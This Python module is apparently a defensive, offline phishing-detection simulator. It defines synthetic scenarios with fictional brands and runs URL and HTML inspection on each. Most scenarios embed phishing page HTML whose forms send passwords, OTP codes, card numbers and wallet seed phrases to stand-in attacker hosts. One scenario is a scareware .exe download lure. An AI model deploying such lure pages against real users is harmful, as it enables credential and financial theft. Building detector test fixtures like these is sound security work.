"""MODE A: Deterministic, offline synthetic phishing simulator (fictional brands only)."""

from __future__ import annotations

from typing import Any

SIMULATOR_SCENARIOS: dict[str, dict[str, Any]] = {
    "fake_bank_login": {
        "id": "fake_bank_login",
        "title": "Fake Bank Login (Aurelia Trust)",
        "category": "credential_harvesting",
        "url": "https://aurelia-trust-verify.login-portal.example/auth/session",
        "final_url": "https://aurelia-trust-verify.login-portal.example/auth/session",
        "redirect_chain": [
            "https://aurelia-trust-verify.login-portal.example/auth/session",
        ],
        "brand_claimed": "Aurelia Trust Bank",
        "official_domain": "aureliatrust.example",
        "synthetic_label": "SYNTHETIC DEMONSTRATION FIXTURE — FICTIONAL BRAND",
        "summary": "Simulates an urgent bank account suspension lure with a cross-domain credential form.",
        "network_observations": [
            {"type": "document", "url": "https://aurelia-trust-verify.login-portal.example/auth/session", "status": 200},
            {"type": "form_target", "url": "https://collect-auth.example-bad.invalid/harvest", "status": "blocked_in_simulator"},
        ],
        "download_attempts": [],
        "html": """<!doctype html>
<html><head><title>Aurelia Trust Bank — Urgent Account Verification</title></head>
<body>
  <div class="banner">URGENT: Your Aurelia Trust account will be suspended within 2 hours unless you verify immediately.</div>
  <form action="https://collect-auth.example-bad.invalid/harvest" method="post">
    <input type="text" name="username" placeholder="Customer ID" />
    <input type="password" name="password" placeholder="Password" />
    <input type="text" name="otp_code" placeholder="6-digit OTP" />
    <button type="submit">Verify &amp; Unlock Account</button>
  </form>
</body></html>""",
    },
    "fake_delivery_payment": {
        "id": "fake_delivery_payment",
        "title": "Fake Delivery Customs Fee (SwiftParcel)",
        "category": "payment_lure",
        "url": "https://swiftparcel-fee-clear.example/pay?pkg=SP-8821",
        "final_url": "https://swiftparcel-fee-clear.example/pay?pkg=SP-8821",
        "redirect_chain": [
            "https://swiftparcel-fee-clear.example/pay?pkg=SP-8821",
        ],
        "brand_claimed": "SwiftParcel Express",
        "official_domain": "swiftparcel.example",
        "synthetic_label": "SYNTHETIC DEMONSTRATION FIXTURE — FICTIONAL BRAND",
        "summary": "Simulates a parcel customs fee request asking for card number and CVV under deadline pressure.",
        "network_observations": [
            {"type": "document", "url": "https://swiftparcel-fee-clear.example/pay?pkg=SP-8821", "status": 200},
        ],
        "download_attempts": [],
        "html": """<!doctype html>
<html><head><title>SwiftParcel Express — Customs Hold Notice</title></head>
<body>
  <p>Final Notice: Package SP-8821 is held. Pay $2.95 customs fee immediately or parcel is returned.</p>
  <form action="https://card-drop.example-bad.invalid/submit" method="post">
    <input type="text" name="card_number" placeholder="Card Number" />
    <input type="text" name="cvv" placeholder="CVV" />
    <input type="text" name="pin" placeholder="PIN" />
    <button type="submit">Pay Customs Fee Now</button>
  </form>
</body></html>""",
    },
    "fake_password_reset": {
        "id": "fake_password_reset",
        "title": "Fake Password Reset (NovaCloud IDN)",
        "category": "homograph_credential",
        "url": "https://xn--novaclud-21a.example/reset-password",
        "final_url": "https://xn--novaclud-21a.example/reset-password",
        "redirect_chain": [
            "https://xn--novaclud-21a.example/reset-password",
        ],
        "brand_claimed": "NovaCloud Workspace",
        "official_domain": "novacloud.example",
        "synthetic_label": "SYNTHETIC DEMONSTRATION FIXTURE — FICTIONAL BRAND",
        "summary": "Simulates a punycode/IDN lookalike domain prompting for current password confirmation.",
        "network_observations": [
            {"type": "document", "url": "https://xn--novaclud-21a.example/reset-password", "status": 200},
        ],
        "download_attempts": [],
        "html": """<!doctype html>
<html><head><title>NovaCloud Workspace — Password Expiration</title></head>
<body>
  <p>Security Alert: Your NovaCloud password expires today. Confirm your current password immediately.</p>
  <form action="https://xn--novaclud-21a.example/capture" method="post">
    <input type="email" name="email" placeholder="Work Email" />
    <input type="password" name="current_password" placeholder="Current Password" />
    <input type="password" name="new_password" placeholder="New Password" />
    <button type="submit">Reset Password</button>
  </form>
</body></html>""",
    },
    "fake_crypto_giveaway": {
        "id": "fake_crypto_giveaway",
        "title": "Fake Crypto Giveaway (Solarix Vault)",
        "category": "crypto_seed_theft",
        "url": "https://solarix-airdrop-bonus.claim-portal.example/wallet",
        "final_url": "https://solarix-airdrop-bonus.claim-portal.example/wallet",
        "redirect_chain": [
            "https://solarix-airdrop-bonus.claim-portal.example/wallet",
        ],
        "brand_claimed": "Solarix Vault",
        "official_domain": "solarix.example",
        "synthetic_label": "SYNTHETIC DEMONSTRATION FIXTURE — FICTIONAL BRAND",
        "summary": "Simulates a 2x token giveaway requesting a wallet recovery seed phrase.",
        "network_observations": [
            {"type": "document", "url": "https://solarix-airdrop-bonus.claim-portal.example/wallet", "status": 200},
        ],
        "download_attempts": [],
        "html": """<!doctype html>
<html><head><title>Solarix Vault — Official 2x Airdrop Claim</title></head>
<body>
  <p>Limited time! Connect your Solarix wallet and enter your 12-word recovery seed phrase to claim 2x tokens.</p>
  <form action="https://seed-vault.example-bad.invalid/import" method="post">
    <input type="text" name="seed_phrase" placeholder="12 or 24 word mnemonic seed phrase" />
    <button type="submit">Claim Airdrop</button>
  </form>
</body></html>""",
    },
    "fake_social_login": {
        "id": "fake_social_login",
        "title": "Fake Social Login via Shortener (VerveConnect)",
        "category": "redirect_impersonation",
        "url": "https://short.example/r/verve-99",
        "final_url": "https://verveconnect-security-alert.example/checkpoint",
        "redirect_chain": [
            "https://short.example/r/verve-99",
            "https://verveconnect-security-alert.example/checkpoint",
        ],
        "brand_claimed": "VerveConnect",
        "official_domain": "verveconnect.example",
        "synthetic_label": "SYNTHETIC DEMONSTRATION FIXTURE — FICTIONAL BRAND",
        "summary": "Simulates a shortened link redirecting to a lookalike social-media security checkpoint.",
        "network_observations": [
            {"type": "redirect", "url": "https://short.example/r/verve-99", "status": 302},
            {"type": "document", "url": "https://verveconnect-security-alert.example/checkpoint", "status": 200},
        ],
        "download_attempts": [],
        "html": """<!doctype html>
<html><head><title>VerveConnect — Unusual Login Checkpoint</title></head>
<body>
  <p>Someone tried to access your VerveConnect profile. Sign in below within 30 minutes to prevent permanent deletion.</p>
  <form action="https://verve-harvest.example-bad.invalid/login" method="post">
    <input type="text" name="handle" placeholder="Username or Email" />
    <input type="password" name="password" placeholder="Password" />
    <button type="submit">Confirm Identity</button>
  </form>
</body></html>""",
    },
    "fake_tech_support": {
        "id": "fake_tech_support",
        "title": "Fake Tech Support Warning (WinGuard)",
        "category": "malware_download_lure",
        "url": "https://winguard-support-fix.example/system-alert",
        "final_url": "https://winguard-support-fix.example/system-alert",
        "redirect_chain": [
            "https://winguard-support-fix.example/system-alert",
        ],
        "brand_claimed": "WinGuard Defender",
        "official_domain": "winguard.example",
        "synthetic_label": "SYNTHETIC DEMONSTRATION FIXTURE — FICTIONAL BRAND",
        "summary": "Simulates a scareware alert attempting an unexpected executable download.",
        "network_observations": [
            {"type": "document", "url": "https://winguard-support-fix.example/system-alert", "status": 200},
            {"type": "download_blocked", "url": "https://winguard-support-fix.example/files/SupportAgent_Fix.exe", "status": "blocked"},
        ],
        "download_attempts": [
            {"filename": "SupportAgent_Fix.exe", "mime": "application/x-msdownload", "blocked": True}
        ],
        "html": """<!doctype html>
<html><head><title>WinGuard Critical System Alert</title></head>
<body>
  <p>CRITICAL WARNING: 4 Trojans detected! Do not close this window. Download SupportAgent_Fix.exe immediately or call support.</p>
  <a href="https://winguard-support-fix.example/files/SupportAgent_Fix.exe">Download Security Patch (.exe)</a>
</body></html>""",
    },
    "benign_control": {
        "id": "benign_control",
        "title": "Benign Website Control (Veridian University)",
        "category": "benign_control",
        "url": "https://veridian-edu.example/courses/spring",
        "final_url": "https://veridian-edu.example/courses/spring",
        "redirect_chain": [
            "https://veridian-edu.example/courses/spring",
        ],
        "brand_claimed": "Veridian University",
        "official_domain": "veridian-edu.example",
        "synthetic_label": "SYNTHETIC DEMONSTRATION FIXTURE — BENIGN CONTROL",
        "summary": "Clean academic course catalog page with no credential requests, urgency lures, or unexpected redirects.",
        "network_observations": [
            {"type": "document", "url": "https://veridian-edu.example/courses/spring", "status": 200},
        ],
        "download_attempts": [],
        "html": """<!doctype html>
<html><head><title>Veridian University — Spring Course Catalog</title></head>
<body>
  <h1>Spring Semester Engineering Seminars</h1>
  <p>Browse open lectures, office hours, and reading lists for the upcoming term.</p>
  <a href="/syllabus.pdf">View Public Syllabus (PDF)</a>
</body></html>""",
    },
}


def list_scenarios() -> list[dict[str, Any]]:
    """Return metadata for all available local synthetic scenarios."""
    return [
        {
            "id": s["id"],
            "title": s["title"],
            "category": s["category"],
            "url": s["url"],
            "synthetic_label": s["synthetic_label"],
            "summary": s["summary"],
        }
        for s in SIMULATOR_SCENARIOS.values()
    ]


def run_simulation(scenario_id: str) -> dict[str, Any]:
    """Execute deterministic Mode A inspection on a synthetic local scenario."""
    if scenario_id not in SIMULATOR_SCENARIOS:
        raise ValueError(f"Unknown synthetic scenario '{scenario_id}'.")

    from backend.mirage.inspector import derive_mirage_verdict, inspect_html_document
    from backend.mirage.url_analyzer import analyze_static_url

    scenario = SIMULATOR_SCENARIOS[scenario_id]
    static_res = analyze_static_url(scenario["url"], resolve_dns=False)
    dom_res = inspect_html_document(
        scenario["html"],
        page_url=scenario["final_url"],
        brand_claimed=scenario.get("brand_claimed"),
        official_domain=scenario.get("official_domain"),
    )

    verdict_info = derive_mirage_verdict(
        static_res=static_res,
        dom_res=dom_res,
        redirect_chain=scenario["redirect_chain"],
        download_attempts=scenario["download_attempts"],
        mode="simulator",
    )

    return {
        "mode": "simulator",
        "synthetic_label": scenario["synthetic_label"],
        "scenario_id": scenario["id"],
        "scenario_title": scenario["title"],
        "submitted_url": scenario["url"],
        "final_url": scenario["final_url"],
        "redirect_chain": scenario["redirect_chain"],
        "page_title": dom_res["page_title"],
        "visible_text_excerpt": dom_res["visible_text_excerpt"],
        "static_analysis": static_res,
        "dom_analysis": dom_res,
        "network_observations": scenario["network_observations"],
        "download_attempts": scenario["download_attempts"],
        **verdict_info,
    }
